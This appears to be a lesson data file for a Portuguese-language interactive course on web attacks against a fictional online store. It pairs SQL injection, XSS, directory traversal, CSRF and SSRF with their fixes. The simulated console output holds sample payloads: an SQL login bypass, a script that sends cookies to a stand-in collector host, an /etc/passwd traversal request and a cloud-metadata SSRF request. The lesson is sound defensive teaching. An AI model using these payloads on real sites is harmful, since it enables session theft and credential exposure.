/* Cyber Visual — data/lessons/web.js
   Lição: Ataques web — SQLi, XSS e OWASP Top 10.
   A loja online da Aurora Tech: SQL injection → parametrização; XSS armazenado → escape + CSP + HttpOnly;
   directory traversal; CSRF e SSRF; e no fim WAF, SAST/DAST e o OWASP Top 10.
   Formato da cena e marcações do console: ver data/lessons/ransomware.js. */
(function () {
  const N = (id, o) => Object.assign({ id }, o || {});
  const B = (sx, sy, w, d, h, c, ic, lb) => ({ cx: (sx + sy) / 2, cy: (sy - sx) / 2, w, d, h, c, ic, lb });

  const BASE = ['ana', 'atk', 'web', 'db', 'fs'];
  const LINKS = [['ana', 'web'], ['web', 'db'], ['web', 'fs']];
  const ATK = [['atk', 'web', 'bad']];
  const BROWSE = { p: ['ana', 'web', 'db'], d: 2 };
  const BACK = { p: ['db', 'web', 'ana'], d: 2, w: 1.1 };

  const L = {
    id: 'web',
    title: 'Ataques web: SQLi, XSS e OWASP Top 10',
    lede: 'Quando o texto digitado num formulário vira comando: veja SQL injection, XSS, directory traversal, CSRF e SSRF atacando uma loja online, e a correção de cada um.',
    min: 16, lvl: 'Iniciante',
    metrics: ['Ataque', 'Falha no código', 'Impacto', 'Defesa'],
    legend: [['ok', 'navegação normal'], ['bad', 'ataque'], ['rest', 'resposta segura']],

    pos: {
      atk:  B(-22, -4,  2.2, 2.2, 38, 'red',    'hood',   'Atacante'),
      evil: B(-24,  4,  2,   2,   30, 'red',    'cloud',  'Site malicioso'),
      ana:  B(-16,  8,  2.2, 2.2, 30, 'slate',  'pc',     'Navegador da Ana'),
      waf:  B(-8,   0,  2,   2,   36, 'green',  'shield', 'WAF'),
      web:  B(0,    0,  2.4, 2.4, 48, 'blue',   'server', 'Aplicação da loja'),
      db:   B(8,   -5,  2.4, 2.4, 50, 'blue',   'db',     'Banco de dados'),
      fs:   B(8,    5,  2.2, 2.2, 40, 'slate',  'doc',    'Arquivos do servidor'),
      meta: B(15,   0,  2,   2,   32, 'violet', 'key',    'Serviço interno da nuvem')
    },
    zones: [
      { id: 'inet', lb: 'INTERNET',     c: 'red',  ids: ['atk', 'evil', 'ana'] },
      { id: 'loja', lb: 'LOJA ONLINE',  c: 'blue', ids: ['web', 'db', 'fs', 'meta'] }
    ],

    learn: [
      { t: 'Entender SQL injection e consultas parametrizadas', at: 2 },
      { t: 'Diferenciar XSS refletido, armazenado e DOM', at: 3 },
      { t: 'Bloquear XSS com escape, CSP e cookie HttpOnly', at: 4 },
      { t: 'Reconhecer directory traversal', at: 5 },
      { t: 'Diferenciar CSRF e SSRF', at: 6 },
      { t: 'Usar WAF, SAST, DAST e o OWASP Top 10', at: 7 }
    ],

    exam: {
      items: [
        'Na <b>injeção</b> de SQL, de comando ou de LDAP, o dado enviado pelo usuário vira código executado. A defesa é usar consultas <b>parametrizadas</b> e validar a entrada.',
        'No <b>XSS</b> (cross-site scripting), um script injetado roda no navegador de <b>outra pessoa</b>. Ele pode ser refletido (vem no link), armazenado (fica salvo no site) ou baseado em DOM (acontece na própria página, dentro do navegador). A defesa é escapar a saída e usar <b>CSP</b> (política de segurança de conteúdo) e cookies <b>HttpOnly</b>.',
        'No <b>CSRF</b> (falsificação de requisição entre sites), um site malicioso faz o navegador da vítima enviar um pedido usando a sessão dela. No <b>SSRF</b> (falsificação de requisição do lado do servidor), o servidor é enganado e faz um pedido para dentro da própria rede.',
        'No <b>directory traversal</b>, o atacante usa <code>../</code> para sair da pasta permitida. Também caem na prova buffer overflow, race condition (TOCTOU, quando algo muda entre a verificação e o uso), replay e escalonamento de privilégio.',
        'O desenvolvimento seguro inclui validação de entrada, <b>SAST</b> (análise do código-fonte), <b>DAST</b> (teste do app em execução), análise de dependências e <b>WAF</b> (firewall de aplicação web). A referência é o <b>OWASP Top 10</b>: na edição de 2025, injeção é a categoria A05, e SSRF passou a fazer parte de controle de acesso, a A01.',
        'Os <b>segredos no código</b> (senhas e chaves escritas direto no código, ou <i>hardcoded</i>) vazam por repositórios públicos, então use um cofre de segredos e faça <b>varredura de segredos</b> no repositório. A <b>assinatura de código</b> prova quem publicou o pacote e que ele não foi alterado.'
      ],
      terms: ['SQL injection', 'Consulta parametrizada', 'Validação de entrada', 'XSS', 'CSP', 'Cookie HttpOnly', 'Directory traversal', 'CSRF', 'SSRF', 'Buffer overflow', 'Race condition', 'WAF', 'SAST', 'DAST', 'OWASP Top 10', 'Segredo hardcoded', 'Varredura de segredos', 'Assinatura de código']
    },

    termAll: [
      ['whoami', 'dev — time da loja online da Aurora Tech'],
      ['date', 'sex 04 dez 2026 11:14:09 -03']
    ],

    steps: [
      /* 1 */ {
        k: 'con', short: 'Como funciona', t: 'Como uma aplicação web funciona',
        body: [
          'A Ana busca um produto na loja. O navegador manda um <b>pedido</b> (HTTP) para a aplicação, que monta uma consulta ao banco de dados e devolve a <b>resposta</b> como uma página.',
          'Em cada etapa, a aplicação recebe texto vindo de fora: busca, login, comentário, nome de arquivo. Quase todo ataque web começa no mesmo erro: <b>tratar esse texto como se fosse confiável</b>.'
        ],
        tip: ['key', 'Regra de ouro do desenvolvimento seguro: <b>toda entrada é hostil até prova em contrário</b>. Valide na entrada e trate na saída.'],
        cap: 'Pedido do navegador (azul) → aplicação → banco de dados → resposta de volta.',
        m: ['—', '—', '—', '—'],
        scene: { nodes: ['ana', 'web', 'db', 'fs'], links: LINKS, packets: [BROWSE, BACK] },
        term: {
          chips: ['curl -s "https://loja.aurora-tech.com/busca?q=tenis"', 'cat busca.py'],
          cmds: [
            ['curl -s "https://loja.aurora-tech.com/busca?q=tenis"', '<h1>Resultados para "tenis"</h1>\n<li>Tênis Corrida Azul — R$ 299</li>\n<li>Tênis Casual Preto — R$ 249</li>'],
            ['cat busca.py', 'q = request.args["q"]                       [d]# texto digitado pela Ana[/]\nsql = "SELECT nome, preco FROM produtos WHERE nome LIKE \'%" + q + "%\'"\nresultados = banco.execute(sql)\n[y]Repare: o texto do usuário é colado dentro do comando SQL.[/]']
          ]
        }
      },

      /* 2 */ {
        k: 'atk', short: 'SQL injection', t: 'SQL injection: o texto vira comando',
        body: [
          'No login, o atacante digita no campo de usuário: <code>admin\'--</code>. A aplicação monta a consulta colando o texto, e o resultado fica assim: <code>... WHERE usuario = \'admin\'--\' AND senha = \'...\'</code>.',
          'O <code>--</code> transforma o resto em comentário: a checagem da senha some e ele entra como administrador. Com variações (<code>UNION SELECT</code>), dá para ler qualquer tabela do banco. Isso é <b>SQL injection</b>.'
        ],
        tip: ['warn', 'Injeção não é só SQL: comandos do sistema operacional, LDAP e XML sofrem do mesmo problema quando montam comandos com texto do usuário.'],
        cap: 'O texto do atacante atravessa a aplicação e vira parte do comando executado no banco.',
        chg: [['!', 'Login de admin sem senha'], ['!', 'Tabela de clientes lida inteira']],
        cmd: 'login --usuario "admin\'--" --senha "qualquer"',
        m: ['SQL injection', 'consulta concatenada', 'banco exposto', '—'],
        scene: {
          nodes: ['ana', 'atk', N('web', { st: 'infected', tag: ["admin'--", 'red'] }), N('db', { st: 'infected', tag: ['tabela clientes lida', 'red'] }), 'fs'],
          links: LINKS.concat(ATK),
          packets: [{ p: ['atk', 'web', 'db'], k: 'bad', d: 2.2 }, { p: ['db', 'web', 'atk'], k: 'bad', d: 2.2, w: 1.2 }]
        },
        term: {
          chips: ['login --usuario "admin\'--" --senha "qualquer"', 'cat login.py'],
          cmds: [
            ['login --usuario "admin\'--" --senha "qualquer"', 'Consulta montada pela aplicação:\nSELECT * FROM usuarios WHERE usuario = \'[r]admin\'--[/]\' AND senha = \'qualquer\'\n                                            [d]└─ tudo depois do -- virou comentário[/]\n[r]Bem-vindo, admin![/]'],
            ['cat login.py', 'u = request.form["usuario"]\ns = request.form["senha"]\nsql = "SELECT * FROM usuarios WHERE usuario = \'" + [r]u[/] + "\' AND senha = \'" + [r]s[/] + "\'"\n[y]Concatenar texto do usuário em SQL é a causa raiz.[/]']
          ]
        }
      },

      /* 3 */ {
        k: 'def', short: 'Parametrizar', t: 'Defesa: consultas parametrizadas',
        body: [
          'A correção é separar <b>código</b> de <b>dado</b>. Numa <b>consulta parametrizada</b> (<i>prepared statement</i>), o comando vai com espaços reservados e o texto do usuário vai à parte, sempre tratado como valor, nunca como SQL.',
          'Junto vêm a <b>validação de entrada</b> (um usuário não precisa de aspas nem de <code>--</code>) e o <b>menor privilégio</b>: a conta que a aplicação usa no banco não pode apagar tabelas nem ler o que não precisa.'
        ],
        tip: ['key', 'Validação de entrada ajuda, mas não substitui a parametrização. A defesa principal contra injeção é nunca montar comando com texto do usuário.'],
        cap: 'O mesmo texto agora chega ao banco como simples valor e a tentativa falha.',
        chg: [['+', 'Consultas parametrizadas em todo o código'], ['+', 'Validação de entrada no login'], ['+', 'Usuário do banco com permissão mínima']],
        cmd: 'cat login_corrigido.py',
        m: ['SQL injection', 'CORRIGIDO', 'NENHUM', 'parametrização'],
        scene: {
          nodes: ['ana', 'atk', N('web', { bd: ['PARAMETRIZADA', 'green'] }), N('db', { bd: ['MENOR PRIVILÉGIO', 'green'] }), 'fs'],
          links: LINKS.concat(ATK),
          packets: [{ p: ['atk', 'web', 'db'], k: 'bad', d: 2.2, blk: true }, BROWSE]
        },
        term: {
          chips: ['cat login_corrigido.py', 'login --usuario "admin\'--" --senha "qualquer"'],
          cmds: [
            ['cat login_corrigido.py', 'sql = "SELECT * FROM usuarios WHERE usuario = [g]%s[/]"\nlinha = banco.execute(sql, [g](u,)[/])   [d]# o valor vai separado do comando[/]\nif linha and verifica_hash(s, linha.senha_hash): ...'],
            ['login --usuario "admin\'--" --senha "qualquer"', 'O banco procurou um usuário chamado literalmente [c]admin\'--[/].\n[g]Usuário ou senha inválidos.[/]']
          ]
        }
      },

      /* 4 */ {
        k: 'atk', short: 'XSS', t: 'XSS: o script que roda no navegador dos outros',
        body: [
          'O atacante deixa uma avaliação num produto. No meio do texto, esconde um <code>&lt;script&gt;</code>. A loja guarda o comentário e o mostra para todo mundo sem tratar.',
          'Quando a Ana abre a página, o navegador dela executa o script como se fosse da loja, e ele envia o <b>cookie de sessão</b> da Ana para o atacante, que entra na conta dela. Isso é <b>XSS armazenado</b>; se o script viesse num link, seria <b>XSS refletido</b>.'
        ],
        tip: ['warn', 'No XSS, a vítima não é o servidor: é o <b>navegador de outro usuário</b>. O site vulnerável vira o meio de entrega.'],
        cap: 'O comentário malicioso é servido à Ana, e o navegador dela manda o cookie dela ao atacante.',
        chg: [['!', 'Comentário com script guardado na loja'], ['!', 'Sessão da Ana roubada']],
        cmd: 'cat comentario_123.html',
        m: ['XSS armazenado', 'saída sem escapar', 'sessão roubada', '—'],
        scene: {
          nodes: [N('ana', { st: 'infected', tag: ['cookie roubado', 'red'] }), 'atk', N('web', { tag: ['comentário com <script>', 'red'] }), 'db', 'fs'],
          links: LINKS.concat(ATK, [['ana', 'atk', 'bad']]),
          packets: [{ p: ['atk', 'web'], k: 'bad', d: 1.6 }, { p: ['web', 'ana'], k: 'bad', d: 1.6, w: 1 }, { p: ['ana', 'atk'], k: 'bad', d: 1.6, w: 2 }]
        },
        term: {
          chips: ['cat comentario_123.html', 'tail -n 1 coletor.log'],
          cmds: [
            ['cat comentario_123.html', '<p>Ótimo tênis, chegou rápido!</p>\n[r]<script>fetch("https://coletor.example/c?" + document.cookie)</script>[/]\n[d]A loja devolve isso exatamente como foi escrito.[/]'],
            ['tail -n 1 coletor.log', '[d]# servidor do atacante[/]\n11:20:31  recebido de 177.x.x.x  [r]sessao=8f3c1e…a92d[/]  (ana.souza)']
          ]
        }
      },

      /* 5 */ {
        k: 'def', short: 'Escape + CSP', t: 'Defesa: escapar a saída, CSP e HttpOnly',
        body: [
          'Primeiro, <b>escapar a saída</b>: antes de mostrar um texto do usuário, a loja troca <code>&lt;</code> por <code>&amp;lt;</code>. O script aparece na tela como texto e nunca é executado.',
          'Depois, camadas extras: um cabeçalho <b>CSP</b> diz ao navegador para só rodar scripts da própria loja, e o cookie de sessão ganha a marca <b>HttpOnly</b>, que impede qualquer script de lê-lo.'
        ],
        tip: ['key', 'Contra XSS: <b>escape</b> na saída é a defesa principal; <b>CSP</b> e <b>HttpOnly</b> limitam o estrago se algo escapar.'],
        cap: 'O comentário chega à Ana como texto inofensivo (verde); nada é enviado ao atacante.',
        chg: [['+', 'Escape de HTML em toda saída'], ['+', 'Cabeçalho Content-Security-Policy'], ['+', 'Cookie de sessão HttpOnly + Secure']],
        cmd: 'curl -sI https://loja.aurora-tech.com/produto/123',
        m: ['XSS', 'CORRIGIDO', 'NENHUM', 'escape + CSP + HttpOnly'],
        scene: {
          nodes: [N('ana', { bd: ['HttpOnly', 'green'] }), 'atk', N('web', { bd: ['ESCAPE + CSP', 'green'] }), 'db', 'fs'],
          links: LINKS.concat(ATK),
          packets: [{ p: ['atk', 'web'], k: 'bad', d: 1.6 }, { p: ['web', 'ana'], k: 'rest', d: 1.6, w: 1 }]
        },
        term: {
          chips: ['curl -sI https://loja.aurora-tech.com/produto/123', 'cat comentario_123.html'],
          cmds: [
            ['curl -si https://loja.aurora-tech.com/produto/123', 'HTTP/2 200\n[g]content-security-policy: script-src \'self\'[/]\n[g]set-cookie: sessao=…; HttpOnly; Secure; SameSite=Lax[/]'],
            ['cat comentario_123.html', '<p>Ótimo tênis, chegou rápido!</p>\n[g]&lt;script&gt;fetch(...)&lt;/script&gt;[/]\n[d]Escapado: o navegador mostra o texto em vez de executar.[/]']
          ]
        }
      },

      /* 6 */ {
        k: 'atk', short: 'Traversal', t: 'Directory traversal: saindo da pasta',
        body: [
          'A loja tem um link para baixar notas fiscais: <code>/download?arquivo=nota_123.pdf</code>. O atacante troca o nome por <code>../../../../etc/passwd</code>.',
          'Cada <code>../</code> sobe uma pasta. Sem validação, a aplicação sai da pasta de notas e entrega arquivos do sistema e até arquivos de configuração com senhas. Isso é <b>directory traversal</b>.'
        ],
        tip: ['key', 'Defesa: nunca use o nome que veio do usuário como caminho. Use uma lista de arquivos permitidos (ou um ID) e confira se o caminho final continua dentro da pasta autorizada.'],
        cap: 'O atacante pede um caminho com ../ e a aplicação entrega arquivos de fora da pasta permitida.',
        chg: [['!', 'Arquivos do sistema expostos pelo download']],
        cmd: 'curl -s "https://loja.aurora-tech.com/download?arquivo=../../../../etc/passwd"',
        m: ['Directory traversal', 'caminho sem validação', 'arquivos expostos', '—'],
        scene: {
          nodes: ['ana', 'atk', N('web', { bd: ['ESCAPE + CSP', 'green'] }), 'db', N('fs', { st: 'infected', tag: ['../../etc/passwd', 'red'] })],
          links: LINKS.concat(ATK),
          packets: [{ p: ['atk', 'web', 'fs'], k: 'bad', d: 2.2 }, { p: ['fs', 'web', 'atk'], k: 'bad', d: 2.2, w: 1.2 }]
        },
        term: {
          chips: ['curl -s "https://loja.aurora-tech.com/download?arquivo=../../../../etc/passwd"', 'cat download.py'],
          cmds: [
            ['curl -s "https://loja.aurora-tech.com/download?arquivo=../../../../etc/passwd"', '[r]root:x:0:0:root:/root:/bin/bash[/]\n[r]www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin[/]\n[r]postgres:x:110:117::/var/lib/postgresql:/bin/bash[/]\n[d]Era para devolver só PDFs da pasta /var/notas.[/]'],
            ['cat download.py', 'nome = request.args["arquivo"]\nreturn send_file("/var/notas/" + [r]nome[/])   [y]# nenhum controle sobre ../[/]']
          ]
        }
      },

      /* 7 */ {
        k: 'atk', short: 'CSRF e SSRF', t: 'Pedidos forjados: CSRF e SSRF',
        body: [
          '<b>CSRF</b>: a Ana, ainda logada na loja, abre um site malicioso. Ele envia escondido um formulário para a loja trocando o e-mail da conta. O navegador anexa o cookie da Ana e a loja obedece, achando que foi ela.',
          '<b>SSRF</b>: a loja tem um recurso de “pré-visualizar link”. O atacante passa um endereço <b>interno</b>, e o próprio servidor busca o serviço interno da nuvem, devolvendo credenciais que nunca deveriam sair de lá.'
        ],
        tip: ['key', 'Diferença: no <b>CSRF</b> quem é enganado é o <b>navegador da vítima</b>; no <b>SSRF</b> é o <b>servidor</b>. Defesas: token anti-CSRF e cookie SameSite; lista de destinos permitidos para o servidor.'],
        cap: 'CSRF: o site malicioso usa o navegador da Ana. SSRF: o atacante usa a loja para alcançar o serviço interno.',
        chg: [['!', 'E-mail da conta da Ana trocado (CSRF)'], ['!', 'Credenciais internas expostas (SSRF)']],
        cmd: 'cat site_malicioso.html',
        m: ['CSRF + SSRF', 'confia em quem pede', 'conta e nuvem expostas', '—'],
        scene: {
          nodes: [N('ana', { tag: ['pedido forjado', 'red'] }), 'atk', 'evil', 'web', 'db', 'fs', N('meta', { st: 'infected', tag: ['credenciais vazadas', 'red'] })],
          links: LINKS.concat(ATK, [['evil', 'ana', 'bad'], ['web', 'meta', 'bad']]),
          packets: [{ p: ['evil', 'ana', 'web'], k: 'bad', d: 2.4 }, { p: ['atk', 'web', 'meta'], k: 'bad', d: 2.4, w: 1.2 }]
        },
        term: {
          chips: ['cat site_malicioso.html', 'curl -s "https://loja.aurora-tech.com/preview?url=http://169.254.169.254/latest/meta-data/"'],
          cmds: [
            ['cat site_malicioso.html', '<form action="https://loja.aurora-tech.com/conta/email" method="POST">\n  <input name="email" value="[r]atacante@exemplo.com[/]">\n</form>\n<script>document.forms[0].submit()</script>\n[d]O navegador da Ana envia o formulário junto com o cookie dela.[/]'],
            ['curl -s "https://loja.aurora-tech.com/preview?url=http://169.254.169.254/latest/meta-data/"', '[d]# 169.254.169.254 é o endereço interno de metadados em nuvens como a AWS[/]\niam/security-credentials/loja-role\n  "AccessKeyId": "[r]ASIA…EXEMPLO[/]"\n  "SecretAccessKey": "[r]…[/]"\n[y]Defesa: IMDSv2 e lista de destinos permitidos no preview.[/]']
          ]
        }
      },

      /* 8 */ {
        k: 'def', short: 'WAF + testes', t: 'Defesa em camadas: WAF, SAST e DAST',
        body: [
          'Um <b>WAF</b> na frente da loja reconhece padrões como <code>\'--</code>, <code>&lt;script&gt;</code> e <code>../</code> e bloqueia antes de chegar à aplicação. Ganha tempo, mas não conserta o código.',
          'O conserto vem do <b>desenvolvimento seguro</b>: <b>SAST</b> analisa o código-fonte a cada commit, <b>DAST</b> ataca a aplicação rodando como um invasor faria, e a análise de dependências avisa sobre bibliotecas vulneráveis. O <b>OWASP Top 10</b> é o mapa dos riscos mais comuns; na edição 2025, as falhas na <b>cadeia de suprimentos de software</b> (bibliotecas e ferramentas de terceiros) ganharam categoria própria.'
        ],
        tip: ['warn', 'WAF é um controle <b>compensatório</b> para falhas de código: ótimo enquanto a correção não sai, péssimo como única defesa.'],
        cap: 'O WAF barra o ataque na entrada; o tráfego da Ana passa normalmente.',
        chg: [['+', 'WAF na frente da loja'], ['+', 'SAST no pipeline de commits'], ['+', 'DAST semanal + análise de dependências']],
        cmd: 'tail -n 3 waf.log',
        m: ['vários', 'revisado', 'BLOQUEADO', 'WAF + SAST/DAST'],
        scene: {
          nodes: ['ana', 'atk', N('waf', { tag: ['BLOQUEADO', 'green'] }), N('web', { bd: ['SAST + DAST', 'green'] }), 'db', 'fs', 'meta'],
          links: [['ana', 'waf'], ['atk', 'waf', 'bad'], ['waf', 'web'], ['web', 'db'], ['web', 'fs']],
          packets: [{ p: ['atk', 'waf'], k: 'bad', d: 1.6, blk: true }, { p: ['ana', 'waf', 'web', 'db'], d: 2.6, w: 0.6 }]
        },
        term: {
          chips: ['tail -n 3 waf.log', 'sast scan', 'owasp top10', 'segredos scan'],
          cmds: [
            ['segredos scan', '[b]REPOSITÓRIO loja-web · VARREDURA DE SEGREDOS[/]\nconfig.py:8      [r]chave de API do gateway escrita no código[/]\n.env.exemplo:3   senha de exemplo “troque-me” [g](ok, não é real)[/]\nhistórico git    [r]chave antiga ainda visível no commit a41f9[/]\nAção: revogar as duas chaves, mover para o cofre de segredos, bloquear commit com segredo'],
            ['tail -n 3 waf.log', '11:40:02  [r]BLOQUEADO[/]  SQLi         usuario=admin\'--\n11:40:09  [r]BLOQUEADO[/]  XSS          comentario=<script>…\n11:40:15  [r]BLOQUEADO[/]  TRAVERSAL    arquivo=../../../../etc/passwd'],
            ['sast scan', '[b]ARQUIVO          LINHA  PROBLEMA                         SEVERIDADE[/]\ndownload.py      3      caminho montado com entrada      [r]alta[/]\npreview.py       12     URL do usuário sem restrição     [r]alta[/]\nconta.py         40     formulário sem token anti-CSRF   [y]média[/]'],
            ['owasp top10', '[b]OWASP Top 10 — edição 2025[/] [d](top10.owasp.org)[/]\n[c]A01 Controle de acesso quebrado (inclui SSRF)[/]\nA02 Configuração insegura\nA03 Falhas na cadeia de suprimentos de software\nA04 Falhas de criptografia\n[c]A05 Injeção (inclui SQLi e XSS)[/]\nA06 Design inseguro\nA07 Falhas de autenticação\nA08 Falhas de integridade de software ou dados\nA09 Falhas de log e alerta de segurança\nA10 Tratamento incorreto de condições excepcionais\n[d]Mudanças desde 2021: SSRF entrou em A01; “componentes vulneráveis” virou cadeia de suprimentos; A10 é nova.[/]']
          ]
        }
      },

      /* 9 */ {
        k: 'sum', short: 'Resumo', t: 'Resumo: ataque, causa e correção',
        body: [
          'Todos os ataques da lição têm a mesma raiz: a aplicação <b>confiou no que veio de fora</b>. Texto virou SQL (injeção), virou script no navegador de outro (XSS), virou caminho de arquivo (traversal) ou virou pedido em nome de alguém (CSRF, SSRF).',
          'A correção mora no código: parametrizar, escapar, validar, usar listas do que é permitido e tokens. WAF, SAST e DAST ajudam a achar e a segurar enquanto o conserto não sai.'
        ],
        tip: ['key', 'Na prova, procure onde o código é executado: no <b>banco</b> (SQLi), no <b>navegador da vítima</b> (XSS, CSRF) ou no <b>servidor</b> buscando algo (SSRF).'],
        cap: 'Loja protegida: WAF na entrada e código corrigido por trás.',
        chg: [['+', 'SQLi → consulta parametrizada'], ['+', 'XSS → escape + CSP + HttpOnly'], ['+', 'Traversal → lista de arquivos permitidos'], ['+', 'CSRF → token + SameSite'], ['+', 'SSRF → destinos permitidos']],
        cmd: 'web resumo',
        m: ['vários', 'CORRIGIDO', 'NENHUM', 'código + WAF'],
        scene: {
          nodes: [N('ana', { bd: ['HttpOnly', 'green'] }), 'atk', 'evil', N('waf', { tag: ['BLOQUEADO', 'green'] }), N('web', { bd: ['CORRIGIDO', 'green'] }), 'db', 'fs', 'meta'],
          links: [['ana', 'waf'], ['atk', 'waf', 'bad'], ['waf', 'web'], ['web', 'db'], ['web', 'fs']],
          packets: [{ p: ['atk', 'waf'], k: 'bad', d: 1.6, blk: true }, { p: ['ana', 'waf', 'web', 'db'], d: 2.6, w: 0.6 }, { p: ['db', 'web', 'waf', 'ana'], k: 'rest', d: 2.6, w: 1.8 }]
        },
        term: {
          chips: ['web resumo'],
          cmds: [
            ['web resumo', '[b]ATAQUE              ONDE EXECUTA          CORREÇÃO PRINCIPAL[/]\n[c]SQL injection[/]       banco de dados        consulta parametrizada\n[c]XSS[/]                 navegador da vítima   escapar a saída + CSP + HttpOnly\n[c]Directory traversal[/] sistema de arquivos   lista de arquivos permitidos\n[c]CSRF[/]                navegador da vítima   token anti-CSRF + SameSite\n[c]SSRF[/]                servidor              lista de destinos permitidos']
          ]
        }
      }
    ]
  };

  window.LESSONS[L.id] = L;
})();
